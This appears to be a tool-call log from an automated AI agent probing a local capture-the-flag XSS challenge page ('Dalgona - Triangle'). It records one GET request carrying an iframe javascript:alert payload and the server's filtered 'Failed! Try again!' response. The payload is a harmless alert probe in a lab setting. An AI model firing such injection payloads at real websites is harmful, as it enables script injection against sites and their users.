# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: probe_iframe_javascript_filter
- **Call ID**: 3KlZkczjShIdH1Ix9Lmaz6R1haW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<iframe src=javascript:alert('XSS')>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32834/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32834/page)
[info] request packet (232 bytes):
GET /page?name=%3Ciframe+src%3Djavascript%3Aalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32834
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32834 is open
[info] dns: 253ns, connect: 186.32µs, server: 184.743551ms, total: 186.108328ms
[info] response: HTTP/1.0 200 OK (body size: 931)
[info] response packet [size:1086] saved to /home/djx/yakit-projects/temp/http-response-2027528578.txt
[info] response packet (1086 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:04:18 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<iframe src=javascript:alert()>">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
